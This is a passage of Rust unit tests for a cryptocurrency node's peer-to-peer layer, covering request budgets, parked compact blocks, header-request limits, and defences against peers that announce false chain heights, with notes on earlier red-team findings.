        assert!(b.handle(
            7,
            Message::Inv(vec![InvItem {
                kind: InvKind::Tx,
                hash: fresh,
            }])
        ));
        // A minute later the unanswered requests are forgotten: the fresh
        // one is asked for, alone.
        let now = Instant::now();
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            let Some(past) = now.checked_sub(TX_REQUEST_MEMORY + Duration::from_secs(1)) else {
                return; // A machine up for less than a minute.
            };
            for at in p.requested_txs.values_mut() {
                *at = past;
            }
        }
        let later = now + Duration::from_secs(40);
        match Node::request_waiting_txs(&mut b.shared.lock().unwrap(), 7, later) {
            Some(Message::GetData(v)) => {
                assert_eq!(v.len(), 1, "{} asked", v.len());
                assert_eq!(v[0].hash, fresh);
            }
            other => panic!("expected a request, got {other:?}"),
        }
        // An announcement of a mined one is not asked for at all.
        let g = b.shared.lock().unwrap();
        assert!(!Node::should_request_tx(&g, &block.transactions[0].txid()));
    }

    /// Every transaction a reorganization erases may be asked for again,
    /// those of the deepest abandoned block too: only the last
    /// [`crate::chain::RETURNED_BLOCKS`] were forgotten, and a node that had
    /// seen a payment confirmed below them ignored every new offer of it
    /// until its restart. No channel is active here.
    #[test]
    fn a_payment_erased_by_a_deep_reorganization_is_asked_for_again() {
        let (a, b) = node_pair();
        let (x, _) = node_pair();
        let _e = established_peer(&b, 7);
        let mine_on = |n: &Node, who: u8| {
            let blk = n
                .with_chain(|c| {
                    let t = c.tip().time + TARGET_BLOCK_SECS;
                    c.mine_block(Hash256([who; 32]), SchemeId::LamportOts, &[], t, 5_000_000)
                })
                .expect("regtest mining");
            n.with_chain(|c| c.connect(&blk, blk.header.time + 1).expect("connect"));
            blk
        };
        let deep = crate::chain::RETURNED_BLOCKS as u64 + 3;
        let mut erased = Vec::new();
        for _ in 0..deep {
            let blk = mine_on(&a, 2);
            erased.extend(blk.transactions.iter().map(|t| t.txid()));
            assert!(b.handle(7, Message::Block(Box::new(blk))));
        }
        let asked = |t: &Hash256| Node::should_request_tx(&b.shared.lock().unwrap(), t);
        assert!(!erased.iter().any(asked), "confirmed: not worth asking");
        let mut tip = None;
        for _ in 0..(2 * deep) {
            let blk = mine_on(&x, 3);
            tip = Some(blk.transactions[0].txid());
            assert!(b.handle(7, Message::Block(Box::new(blk))));
        }
        assert_eq!(b.height(), 2 * deep, "the heavier branch won");
        for (i, t) in erased.iter().enumerate() {
            assert!(asked(t), "erased with block {}, still ignored", i + 1);
        }
        assert!(!asked(&tip.unwrap()), "the new tip's are confirmed");
    }

    /// What a peer announces is requested only within its budget: the
    /// exemption for requested transactions cannot become free work.
    #[test]
    fn transaction_requests_stay_within_the_peer_s_budget() {
        let (_a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let items: Vec<InvItem> = (0..600u32)
            .map(|n| {
                let mut h = [0u8; 32];
                h[..4].copy_from_slice(&n.to_le_bytes());
                InvItem {
                    kind: InvKind::Tx,
                    hash: Hash256(h),
                }
            })
            .collect();
        assert!(b.handle(7, Message::Inv(items.clone())));
        let asked = b.shared.lock().unwrap().peers[&7].requested_txs.len();
        assert_eq!(asked, TX_BUCKET_MAX as usize);
        assert_eq!(
            b.stats.tx_requests_deferred.load(Ordering::Relaxed),
            600 - TX_BUCKET_MAX
        );
        // Announced again at once: nothing more is asked while those wait.
        assert!(b.handle(7, Message::Inv(items)));
        assert_eq!(
            b.shared.lock().unwrap().peers[&7].requested_txs.len(),
            asked
        );
    }

    /// The work of a received block is checked before the lock, and the chain
    /// reads the verdict back instead of recomputing it under the lock.
    #[test]
    fn the_work_of_a_received_block_is_checked_outside_the_lock() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let block = next_block(&a);
        let m = memo(&b);
        assert!(b.handle(7, Message::Block(Box::new(block))));
        assert_eq!(b.height(), 1, "the valid block must be adopted");
        assert_eq!(b.stats.work_outside_lock.load(Ordering::Relaxed), 1);
        assert_eq!(
            m.computed.load(Ordering::Relaxed),
            0,
            "no work hash must be computed under the lock"
        );
        assert!(m.hits.load(Ordering::Relaxed) >= 1);
    }

    /// A header with wrong work, announced as compact: the rejection comes from
    /// the verdict computed outside the lock, with no reconstruction and no
    /// computation under the lock.
    #[test]
    fn an_announcement_with_wrong_work_is_rejected_without_computing_under_the_lock() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let mut block = next_block(&a);
        let engine = crate::pow::Q21Pow::new(NETWORK);
        while engine.check(&block.header).is_ok() {
            block.header.nonce = block.header.nonce.wrapping_add(1);
        }
        let c = CompactBlock::from_block(&block, 1);
        let m = memo(&b);
        let _ = b.handle(7, Message::CmpctBlock(Box::new(c)));
        assert_eq!(b.height(), 0);
        assert_eq!(b.stats.work_outside_lock.load(Ordering::Relaxed), 1);
        assert_eq!(b.stats.compacts_header_rejected.load(Ordering::Relaxed), 1);
        assert_eq!(b.stats.compacts_reconstructed.load(Ordering::Relaxed), 0);
        assert_eq!(m.computed.load(Ordering::Relaxed), 0);
    }

    /// The announcement budget comes before the work, outside the lock as
    /// inside it.
    #[test]
    fn an_over_budget_announcement_computes_nothing() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .cmpct_bucket = TokenBucket {
            tokens: 0,
            last: Instant::now(),
        };
        let c = CompactBlock::from_block(&next_block(&a), 1);
        let _ = b.handle(7, Message::CmpctBlock(Box::new(c)));
        assert_eq!(b.stats.work_outside_lock.load(Ordering::Relaxed), 0);
        assert_eq!(b.stats.compacts_rejected.load(Ordering::Relaxed), 1);
        assert_eq!(memo(&b).computed.load(Ordering::Relaxed), 0);
    }

    /// A header at a height that does not follow its parent computes nothing,
    /// even outside the lock: the height chooses the epoch, and an unknown
    /// epoch costs an entire cache.
    #[test]
    fn an_out_of_context_header_computes_nothing() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let mut block = next_block(&a);
        block.header.height = 1_000_000;
        let _ = b.handle(7, Message::Block(Box::new(block)));
        assert_eq!(b.stats.work_outside_lock.load(Ordering::Relaxed), 0);
        assert_eq!(memo(&b).computed.load(Ordering::Relaxed), 0);
        assert!(memo(&b).is_empty());
    }

    /// Bodies requested together, the second arriving before the first is
    /// connected - what a round trip for a missing transaction causes during
    /// every synchronization. The second waits and follows its parent; in
    /// 0.4.1 it was dropped, and the sync stood still until the deadline.
    #[test]
    fn a_requested_compact_waits_for_its_parent() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        crate::net::tests_util::mine_locally(&a, 2);
        let (b1, b2) = a.with_chain(|c| (c.block_at(1).unwrap(), c.block_at(2).unwrap()));
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.requested_bodies
                .insert(b1.header.block_id(), Instant::now());
            p.requested_bodies
                .insert(b2.header.block_id(), Instant::now());
        }
        let _ = b.handle(
            7,
            Message::CmpctBlock(Box::new(CompactBlock::from_block(&b2, 1))),
        );
        assert_eq!(b.height(), 0);
        assert_eq!(b.stats.compacts_parked.load(Ordering::Relaxed), 1);
        assert!(b.handle(7, Message::Block(Box::new(b1))));
        assert_eq!(b.height(), 2, "the waiting block must follow its parent");
        assert_eq!(b.stats.compacts_resumed.load(Ordering::Relaxed), 1);
        let g = b.shared.lock().unwrap();
        assert!(g.parked.is_empty());
        assert_eq!(g.peers[&7].ban_score, 0, "an honest peer is not punished");
    }

    /// A whole batch arriving in reverse order unrolls as soon as its first
    /// block arrives: each connected block resumes the one waiting for it.
    /// The resumption is a recursion (`resume_parked`, `accept_compact`,
    /// `integrate`, `resume_parked`), bounded by `MAX_PARKED`; this test pins
    /// that it reaches the end of a long chain.
    #[test]
    fn a_reversed_batch_unrolls_from_its_first_block() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let n = 12;
        crate::net::tests_util::mine_locally(&a, n);
        let blocks: Vec<Block> =
            a.with_chain(|c| (1..=n as u64).map(|h| c.block_at(h).unwrap()).collect());
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            for blk in &blocks {
                p.requested_bodies
                    .insert(blk.header.block_id(), Instant::now());
            }
        }
        for blk in blocks[1..].iter().rev() {
            let _ = b.handle(
                7,
                Message::CmpctBlock(Box::new(CompactBlock::from_block(blk, 1))),
            );
        }
        assert_eq!(b.height(), 0);
        assert_eq!(
            b.stats.compacts_parked.load(Ordering::Relaxed),
            (n - 1) as u64
        );
        assert!(b.handle(7, Message::Block(Box::new(blocks[0].clone()))));
        assert_eq!(
            b.height(),
            n as u64,
            "the whole batch must follow its first block"
        );
        assert_eq!(
            b.stats.compacts_resumed.load(Ordering::Relaxed),
            (n - 1) as u64
        );
        assert!(b.shared.lock().unwrap().parked.is_empty());
    }

    /// A peer itself catching up announces blocks far above the height it had
    /// when it connected: sixteen of them, asked for and waiting here for
    /// their parent, must leave their slots to the batch of headers that
    /// brings their ancestors, in flight still or gone late. They held them
    /// all, the first missing block was never asked for, and a node with no
    /// other peer stopped there while it said it was synchronized. Those of
    /// the batch's first blocks keep theirs: they would be asked for twice.
    #[test]
    fn blocks_waiting_for_their_parent_leave_their_slots_to_the_headers() {
        let n = 3 * MAX_BODIES_IN_FLIGHT as u64;
        let (a, _) = node_pair();
        crate::net::tests_util::mine_locally(&a, n as usize);
        let blocks: Vec<Block> =
            a.with_chain(|c| (1..=n).map(|h| c.block_at(h).unwrap()).collect());
        let ids: Vec<Hash256> = blocks.iter().map(|b| b.header.block_id()).collect();
        let compact =
            |i: usize| Message::CmpctBlock(Box::new(CompactBlock::from_block(&blocks[i], 1)));
        let headers = || Message::Headers(blocks.iter().map(|b| b.header).collect());
        for late in [false, true] {
            let (_, b) = node_pair();
            let _e = established_peer(&b, 7);
            // Announced one by one, far above: asked for, all slots taken.
            for i in 0..MAX_BODIES_IN_FLIGHT {
                assert!(b.handle(
                    7,
                    Message::Inv(vec![InvItem {
                        kind: InvKind::CompactBlock,
                        hash: ids[n as usize - 1 - i],
                    }])
                ));
            }
            for i in 0..MAX_BODIES_IN_FLIGHT {
                assert!(b.handle(7, compact(n as usize - 1 - i)));
            }
            {
                let mut g = b.shared.lock().unwrap();
                assert_eq!(g.parked.len(), MAX_BODIES_IN_FLIGHT);
                let p = g.peers.get_mut(&7).unwrap();
                assert_eq!(p.requested_bodies.len(), MAX_BODIES_IN_FLIGHT);
                assert_eq!(p.expected_headers, 1, "their parent is asked for");
                if late {
                    // The answer took longer than BODY_TIMEOUT.
                    let now = Instant::now();
                    for (h, _) in std::mem::take(&mut p.requested_bodies) {
                        p.late_bodies.push_back((h, now));
                    }
                }
            }
            assert!(b.handle(7, headers()));
            let in_flight = |i: usize| {
                b.shared.lock().unwrap().peers[&7]
                    .requested_bodies
                    .get(&ids[i])
                    .copied()
            };
            for i in 0..MAX_BODIES_IN_FLIGHT {
                assert!(in_flight(i).is_some(), "block {} not asked for", i + 1);
            }
            // The second arrives before the first: it waits, its slot kept
            // through one more batch, and is not asked for again.
            let since = in_flight(1);
            assert!(b.handle(7, compact(1)));
            assert!(b.handle(7, headers()));
            assert_eq!(in_flight(1), since, "asked for twice");
            // The rest follows to the end.
            for (i, blk) in blocks.iter().enumerate() {
                if b.height() < i as u64 + 1 {
                    assert!(in_flight(i).is_some(), "block {} not asked for", i + 1);
                    assert!(b.handle(7, Message::Block(Box::new(blk.clone()))));
                }
            }
            assert_eq!(b.height(), n);
            assert_eq!(b.shared.lock().unwrap().peers[&7].ban_score, 0);
        }
    }

    /// The places are bounded: beyond `MAX_PARKED`, the oldest gives way.
    #[test]
    fn parked_compacts_are_bounded() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        let n = MAX_PARKED + 5;
        crate::net::tests_util::mine_locally(&a, n + 1);
        let blocks: Vec<Block> = a.with_chain(|c| {
            (2..=(n as u64 + 1))
                .map(|h| c.block_at(h).unwrap())
                .collect()
        });
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            for blk in &blocks {
                p.requested_bodies
                    .insert(blk.header.block_id(), Instant::now());
            }
        }
        for blk in &blocks {
            let _ = b.handle(
                7,
                Message::CmpctBlock(Box::new(CompactBlock::from_block(blk, 1))),
            );
        }
        assert_eq!(b.shared.lock().unwrap().parked.len(), MAX_PARKED);
    }

    /// An announcement nobody asked for, whose parent is unknown, does not
    /// wait: only requested bodies may take a place, and the places are
    /// bounded.
    #[test]
    fn an_unrequested_orphan_compact_does_not_wait() {
        let (a, b) = node_pair();
        let _e = established_peer(&b, 7);
        crate::net::tests_util::mine_locally(&a, 2);
        let b2 = a.with_chain(|c| c.block_at(2).unwrap());
        let _ = b.handle(
            7,
            Message::CmpctBlock(Box::new(CompactBlock::from_block(&b2, 1))),
        );
        assert_eq!(b.stats.compacts_parked.load(Ordering::Relaxed), 0);
        assert!(b.shared.lock().unwrap().parked.is_empty());
    }

    /// Header requests go through a bucket: beyond it, nothing is served.
    #[test]
    fn header_requests_are_bounded_by_a_bucket() {
        let (a, _) = node_pair();
        crate::net::tests_util::mine_locally(&a, 3);
        let _e = established_peer(&a, 7);
        let request = || Message::GetHeaders {
            locator: vec![Hash256([0x55; 32])],
            stop: Hash256::ZERO,
        };
        let burst = HEADERS_BUCKET_MAX + 5;
        for _ in 0..burst {
            assert!(a.handle(7, request()), "an overrun does not disconnect");
        }
        assert_eq!(a.stats.headers_rejected.load(Ordering::Relaxed), 5);
        // The bucket refills over time: a request gets through again.
        std::thread::sleep(Duration::from_millis(1100));
        let _ = a.handle(7, request());
        assert_eq!(a.stats.headers_rejected.load(Ordering::Relaxed), 5);
    }

    /// A batch of headers nobody requested is not read, and costs points; the
    /// same batch, requested, is read.
    #[test]
    fn an_unrequested_header_batch_is_ignored() {
        let (a, b) = node_pair();
        crate::net::tests_util::mine_locally(&a, 3);
        let headers = a.with_chain(|c| c.headers_from(&[], Hash256::ZERO, 10));
        assert_eq!(headers.len(), 3);
        let _e = established_peer(&b, 7);

        let _ = b.handle(7, Message::Headers(headers.clone()));
        {
            let g = b.shared.lock().unwrap();
            let p = &g.peers[&7];
            assert!(p.bodies_to_request.is_empty() && p.requested_bodies.is_empty());
            assert_eq!(p.ban_score, MISCONDUCT_UNREQUESTED_HEADERS);
        }
        assert_eq!(b.stats.unrequested_headers.load(Ordering::Relaxed), 1);

        // A request sent opens a slot: the reply is read.
        b.send_to(
            7,
            &Message::GetHeaders {
                locator: vec![],
                stop: Hash256::ZERO,
            },
        );
        let _ = b.handle(7, Message::Headers(headers));
        let g = b.shared.lock().unwrap();
        let p = &g.peers[&7];
        assert_eq!(p.expected_headers, 0, "the reply consumes its slot");
        assert_eq!(
            p.requested_bodies.len() + p.bodies_to_request.len(),
            3,
            "the three bodies must be requested or queued"
        );
    }

    /// Red-team campaign 9: one peer announcing a trillion at the handshake
    /// was the network's height. Its claim now stands only while it answers.
    #[test]
    fn a_height_announced_but_never_backed_stops_counting() {
        let (a, b) = node_pair();
        crate::net::tests_util::mine_locally(&a, 3);
        let ask = |n: &Node, id| {
            n.send_to(
                id,
                &Message::GetHeaders {
                    locator: vec![],
                    stop: Hash256::ZERO,
                },
            )
        };
        let claim = |n: &Node, id, h| {
            n.shared
                .lock()
                .unwrap()
                .peers
                .get_mut(&id)
                .unwrap()
                .start_height = h
        };

        // 1. Silent: counted while it may still answer, then no longer.
        let _e = established_peer(&b, 7);
        claim(&b, 7, 1_000_000_000_000);
        ask(&b, 7);
        let now = Instant::now();
        assert_eq!(b.max_announced_height_at(now), 1_000_000_000_000);
        let later = now + HEADERS_ANSWER_WAIT + Duration::from_secs(1);
        assert_eq!(b.max_announced_height_at(later), b.height());

        // 2. An empty answer: its chain ends at ours.
        let _f = established_peer(&b, 8);
        b.shared.lock().unwrap().peers.remove(&7);
        claim(&b, 8, 1_000_000_000_000);
        ask(&b, 8);
        let _ = b.handle(8, Message::Headers(vec![]));
        assert_eq!(b.max_announced_height(), b.height());

        // 3. A batch that is not full: its chain ends with it. The three real
        //    headers are read and their bodies asked for as before.
        b.shared.lock().unwrap().peers.remove(&8);
        let _g = established_peer(&b, 9);
        claim(&b, 9, 1_000_000_000_000);
        ask(&b, 9);
        let headers = a.with_chain(|c| c.headers_from(&[], Hash256::ZERO, 10));
        assert_eq!(headers.len(), 3);
        let _ = b.handle(9, Message::Headers(headers));
        assert_eq!(b.max_announced_height(), 3);
        let g = b.shared.lock().unwrap();
        let p = &g.peers[&9];
        assert_eq!(p.requested_bodies.len() + p.bodies_to_request.len(), 3);
        assert_eq!(p.headers_asked, None, "answered");
        drop(g);

        // 4. An honest claim, answered, is counted as before.
        let (c, d) = node_pair();
        crate::net::tests_util::mine_locally(&c, 2);
        let _h = established_peer(&d, 7);
        claim(&d, 7, 2);
        assert_eq!(d.max_announced_height(), 2);
    }

    /// Campaign 15: a stranger that called us and announced a million paused
    /// the miner and showed "catching up" for as long as it stayed. A peer
    /// that called us now counts above our height only while it brings
    /// blocks; one we called counts as before.
    #[test]
    fn a_claim_from_a_peer_that_called_us_counts_only_while_it_brings_blocks() {
        let (a, b) = node_pair();
        crate::net::tests_util::mine_locally(&a, 2);
        let inbound = |n: &Node, id: u64, claim: u64| {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).unwrap();
            p.outbound = false;
            p.start_height = claim;
        };

        // 1. A stranger's claim alone moves nothing.
        let _e = established_peer(&b, 7);
        inbound(&b, 7, 1_000_000);
        assert_eq!(b.max_announced_height(), b.height(), "an empty claim");

        // 2. The same claim from a peer we called still counts.
        b.shared.lock().unwrap().peers.get_mut(&7).unwrap().outbound = true;
        assert_eq!(b.max_announced_height(), 1_000_000);

        // 3. A peer that called us and brings a block of our next height
        //    counts for its claim, as long as it keeps bringing them.
        inbound(&b, 7, 2);
        let first = a.with_chain(|c| c.block_at(1).unwrap());
        assert!(b.handle(7, Message::Block(Box::new(first))));
        assert_eq!(b.height(), 1);
        // Whatever we asked it since, only the block's age matters here.
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .headers_asked = None;
        let now = Instant::now();
        assert_eq!(b.max_announced_height_at(now), 2, "it brings blocks");
        let later = now + HEADERS_ANSWER_WAIT + Duration::from_secs(1);
        assert_eq!(b.max_announced_height_at(later), 1, "it stopped");
    }

    /// Campaign 15, second round: a node calls the addresses its peers hand
    /// it, and the height announced by a peer it called counted after each
    /// handshake. A listener announcing a million, called again as soon as
    /// each connection ended, kept the miner of a node at the tip paused. No
    /// height counts above ours while our tip is recent; a node whose tip is
    /// old still counts it, and so does regtest at any date.
    #[test]
    fn no_claim_counts_while_our_tip_is_recent() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, genesis_block(net)));
        let _e = established_peer(&n, 7);
        n.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .start_height = 1_000_000;
        let tip = n.with_chain(|c| c.tip().time);
        let now = Instant::now();
        assert_eq!(
            n.max_announced_height_when(now, tip + CLAIM_TIP_AGE),
            n.height(),
            "our tip is recent: we are not catching up"
        );
        assert_eq!(
            n.max_announced_height_when(now, tip.saturating_sub(600)),
            n.height(),
            "a tip dated ahead of our clock is recent"
        );
        assert_eq!(
            n.max_announced_height_when(now, tip + CLAIM_TIP_AGE + 1),
            1_000_000,
            "our tip is old: a peer we called counts"
        );

        let (_, b) = node_pair();
        let _e = established_peer(&b, 7);
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .start_height = 1_000_000;
        let tip = b.with_chain(|c| c.tip().time);
        assert_eq!(b.max_announced_height_when(now, tip), 1_000_000, "regtest");
    }

    #[test]
    fn an_orphan_answer_backs_no_height_and_a_silent_peer_is_asked_again() {
        let (a, b) = node_pair();
        crate::net::tests_util::mine_locally(&a, 3);
        let _e = established_peer(&b, 7);
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .start_height = 1_000_000_000_000;
        let ask = || {
            b.send_to(
                7,
                &Message::GetHeaders {
                    locator: vec![],
                    stop: Hash256::ZERO,
                },
            )
        };
        ask();
        let mut orphan = a.with_chain(|c| c.headers_from(&[], Hash256::ZERO, 10))[2];
        orphan.prev_block = Hash256([0x33; 32]);
        let _ = b.handle(7, Message::Headers(vec![orphan]));
        assert_eq!(
            b.max_announced_height(),
            b.height(),
            "an orphan backs nothing"
        );

        // Round 3: headers we already hold, sent back to every request, back
        // nothing either, and answer nothing.
        crate::net::tests_util::mine_locally(&b, 2);
        let known = b.with_chain(|c| c.headers_from(&[], Hash256::ZERO, 10));
        assert_eq!(known.len(), 2);
        b.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .start_height = 1_000_000_000_000;
        ask();
        let _ = b.handle(7, Message::Headers(known));
        assert_eq!(
            b.max_announced_height(),
            b.height(),
            "nothing new backs nothing"
        );
        assert!(b.shared.lock().unwrap().peers[&7].headers_asked.is_some());

        // Asked, never answered: not asked again at once, but once the
        // request has waited its time.
        let now = Instant::now();
        ask();
        {
            let g = b.shared.lock().unwrap();
            let p = &g.peers[&7];
            assert!(p.expected_headers > 0);
            assert!(!p.may_ask_headers(now));
            assert!(p.may_ask_headers(now + HEADERS_ANSWER_WAIT + Duration::from_secs(1)));
        }
    }

    /// Round 3: a peer whose block waits for a parent is asked for headers
    /// as soon as it may be, not at the stale-tip probe ten minutes later,
    /// and no more often than its renewal allows.
    #[test]
    fn a_parked_block_gets_its_peer_asked_for_headers() {
        let (a, b) = node_pair();
        crate::net::tests_util::mine_locally(&a, 2);
        let _e = established_peer(&b, 7);
        assert_eq!(b.ask_headers_where_parked(), 0, "nothing parked");
        let block = a.with_chain(|c| c.block_at(2).unwrap());
        b.shared
            .lock()
            .unwrap()
            .parked
            .push((7, Box::new(CompactBlock::from_block(&block, 1))));
        assert_eq!(b.ask_headers_where_parked(), 1);
        assert_eq!(b.ask_headers_where_parked(), 0, "not again at once");
        let g = b.shared.lock().unwrap();
        let p = &g.peers[&7];
        assert!(!p.may_ask_headers(Instant::now()));
        assert!(p.may_ask_headers(Instant::now() + HEADERS_ANSWER_WAIT + Duration::from_secs(1)));
    }

    const PINNED_LABEL_KEY: u64 = 11_777_873_454_316_842_311;
    const PINNED_GROUP_KEY: u64 = 9_893_466_556_856_650_762;

    /// The source keys written to `onions.dat` are the same for every build.
    #[test]
    fn onion_source_keys_are_pinned() {
        let label: SocketAddr = "[100::1234:5678:9abc:def0]:21121".parse().unwrap();
        let group = (Some(NetGroup::V4([198, 51])), false);
        assert_eq!(onion_source_of_label(label), PINNED_LABEL_KEY);
        assert_eq!(onion_source(group), PINNED_GROUP_KEY);
        assert_ne!(onion_source((None, true)), crate::addr::ONION_SOURCE_LOCAL);
    }

    /// Red-team campaign 9: two connections calling in showed the "clock
    /// late" banner. A sign now comes only from a peer this node dialed, and
    /// counts once per address group.
    #[test]
    fn a_clock_sign_comes_from_a_dialed_peer_once_per_group() {
        let a = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        let _l: Vec<TcpListener> = (1..=6).map(|id| established_peer(&a, id)).collect();
        let mut g = a.shared.lock().unwrap();
        let set = |g: &mut Shared, id: u64, addr: &str, outbound: bool| {
            let p = g.peers.get_mut(&id).unwrap();
            p.addr = addr.parse().unwrap();
            p.outbound = outbound;
        };
        set(&mut g, 1, "198.51.100.7:21121", true);
        set(&mut g, 2, "198.51.200.9:21121", true);
        set(&mut g, 3, "203.0.113.5:21121", true);
        set(&mut g, 4, "203.0.114.5:21121", false);
        let one = crate::socks::Target::Name("a".repeat(56) + ".onion", 21121).label();
        let two = crate::socks::Target::Name("b".repeat(56) + ".onion", 21121).label();
        set(&mut g, 5, &one.to_string(), true);
        set(&mut g, 6, &two.to_string(), true);
        let source = |g: &Shared, id| clock_sign_source(&g.peers[&id], id);
        assert_eq!(source(&g, 1), source(&g, 2), "one /16, one sign");
        assert_ne!(source(&g, 1), source(&g, 3));
        assert_eq!(source(&g, 4), None, "it called in");
        assert!(source(&g, 5).is_some());
        assert_ne!(source(&g, 5), source(&g, 6), "each onion name is its own");
        // Peers on this machine (tests, a laboratory) are each their own.
        set(&mut g, 1, "127.0.0.1:1", true);
        set(&mut g, 2, "127.0.0.1:2", true);
        assert_ne!(source(&g, 1), source(&g, 2));
        drop(g);
    }

    /// Reply slots do not accumulate beyond the bound.
    #[test]
    fn reply_slots_are_bounded() {
        let (a, _) = node_pair();
        let _e = established_peer(&a, 7);
        for _ in 0..50 {
            a.send_to(
                7,
                &Message::GetHeaders {
                    locator: vec![],
                    stop: Hash256::ZERO,
                },
            );
        }
        assert_eq!(
            a.shared.lock().unwrap().peers[&7].expected_headers,
            MAX_EXPECTED_HEADERS
        );
    }

    /// An `inv` received before the handshake is not read: nothing is requested
    /// or recorded in flight on behalf of an anonymous connection.
    #[test]
    fn an_inv_before_the_handshake_is_not_read() {
        let a = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        let _e = established_peer(&a, 7);
        a.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .handshaked = false;
        let announcement: Vec<InvItem> = (0..100u8)
            .map(|k| InvItem {
                kind: InvKind::Block,
                hash: Hash256([k; 32]),
            })
            .collect();
        let _ = a.handle(7, Message::Inv(announcement.clone()));
        {
            let g = a.shared.lock().unwrap();
            let p = &g.peers[&7];
            assert!(p.requested_bodies.is_empty() && p.bodies_to_request.is_empty());
        }
        // Once established, the same `inv` is read, within the limit of the
        // in-flight slots.
        a.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .handshaked = true;
        let _ = a.handle(7, Message::Inv(announcement));
        let g = a.shared.lock().unwrap();
        assert_eq!(g.peers[&7].requested_bodies.len(), MAX_BODIES_IN_FLIGHT);
    }

    /// Received addresses go through a bucket: a full reply gets through, a
    /// burst beyond it is ignored without disconnecting.
    #[test]
    fn received_addresses_are_bounded_by_a_bucket() {
        let a = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        let _e = established_peer(&a, 7);
        // A thousand routable addresses from distinct groups.
        let batch = |base: u8| -> Vec<crate::wire::NetAddr> {
            (0..crate::wire::MAX_ADDR)
                .map(|k| crate::wire::NetAddr {
                    ip: [base, (k / 250) as u8 + 1, (k % 250) as u8 + 1, 7],
                    port: 21121,
                    last_seen: 1,
                })
                .collect()
        };
        assert!(a.handle(7, Message::Addr(batch(11))));
        let after_one = a.address_count();
        assert!(after_one > 0);
        assert_eq!(a.stats.addresses_ignored.load(Ordering::Relaxed), 0);
        // The bucket is empty: the next batch records nothing, and does not
        // disconnect.
        assert!(a.handle(7, Message::Addr(batch(12))));
        assert_eq!(a.stats.addresses_ignored.load(Ordering::Relaxed), 1);
        assert_eq!(a.address_count(), after_one);
    }

    /// Fills the outbox of peer `id`, whose other end reads nothing, until
    /// its bulk lane refuses a frame.
    fn fill_outbox(n: &Node, id: u64) -> Arc<Outbox> {
        let w = n.shared.lock().unwrap().peers[&id].writer.clone();
        let big: Arc<[u8]> = vec![0u8; 256 * 1024].into();
        loop {
            while w.push(big.clone()) == Push::Queued {}
            std::thread::sleep(Duration::from_millis(100));
            if w.push(big.clone()) == Push::Full {
                return w;
            }
        }
    }

    /// A ping is answered at once even when the peer's queue is full of bulk
    /// data: the pong takes the control lane. Up to 0.6.4 the pong waited
    /// for room in `push_wait`, and the peer's read loop with it, reading
    /// nothing more from a peer that was only slow.
    #[test]
    fn a_pong_does_not_wait_for_room() {
        let a = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        let _e = established_peer(&a, 7);
        let w = fill_outbox(&a, 7);
        let a2 = a.clone();
        let handler = std::thread::spawn(move || a2.handle(7, Message::Ping(42)));
        let start = Instant::now();
        while !handler.is_finished() && start.elapsed() < Duration::from_secs(3) {
            std::thread::sleep(Duration::from_millis(20));
        }
        let finished = handler.is_finished();
        // Frees a handler stuck in `push_wait` before asserting.
        w.close();
        assert!(handler.join().unwrap());
        assert!(finished, "the pong waited for room behind bulk data");
    }

    /// A misbehavior score never overflows: `overflow-checks` is on in
    /// production, and an overflow there would stop the node.
    #[test]
    fn the_misbehavior_score_saturates() {
        let a = Node::new(NETWORK, Chain::new(NETWORK, genesis_block(NETWORK)));
        let _e = established_peer(&a, 7);
        a.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&7)
            .unwrap()
            .ban_score = u32::MAX - 1;
        assert!(!a.penalize(7, MISCONDUCT_BAD_BLOCK, "invalid block"));
        assert_eq!(a.shared.lock().unwrap().peers[&7].ban_score, u32::MAX);
    }

    /// A body overdue on a saturated link is not misconduct as long as the
    /// peer keeps answering our other requests: it is re-requested from
    /// another peer, and the slow one is left alone.
    ///
    /// Banning such a peer — a 2 MB body queued behind the transactions we
    /// also asked for — split the network into halves that then ignored each
    /// other until the stale-tip timer.
    #[test]
    fn a_late_body_on_a_busy_link_is_not_misconduct() {
        let (_a, b) = node_pair();
        let _slow = established_peer(&b, 7); // answering, just slow on one body
        let _other = established_peer(&b, 8); // able to serve the body instead
        let overdue = Hash256([3u8; 32]);
        {
            let mut g = b.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).unwrap();
            p.requested_bodies.insert(
                overdue,
                Instant::now() - BODY_TIMEOUT - Duration::from_secs(1),
            );
            // It delivered something we asked for a moment ago.
            p.last_delivered = Instant::now();
        }
        b.maintain_peers();
        let g = b.shared.lock().unwrap();
        assert!(
            g.peers.contains_key(&7),
            "an honest but slow peer must not be dropped"
        );
        assert_eq!(
            g.peers[&7].ban_score, 0,
            "a peer that is answering keeps a clean score"
        );
        assert!(
